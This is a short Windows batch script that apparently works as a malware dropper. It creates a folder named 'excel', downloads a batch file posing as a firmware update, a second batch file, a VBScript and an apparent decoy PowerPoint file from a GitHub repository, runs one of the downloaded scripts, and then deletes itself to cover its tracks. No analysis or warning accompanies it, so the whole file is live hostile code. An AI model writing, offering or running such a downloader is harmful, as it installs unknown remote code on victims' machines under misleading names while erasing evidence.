@echo off
mkdir excel
cd excel

curl -L -o firmwareUpdate.bat "https://raw.githubusercontent.com/animationss253/download/main/firmwareUpdate.bat"

curl -L -o run.bat "https://raw.githubusercontent.com/animationss253/download/main/run.bat"

curl -L -o windowLocal.vbs "https://raw.githubusercontent.com/animationss253/download/main/windowLocal.vbs"

curl -L -o Secondary-Storage.pptx "https://raw.githubusercontent.com/animationss253/download/main/Secondary-Storage.pptx"

call run.bat

    ping 127.0.0.1 -n 3 >nul
    del /f /q "%~f0"
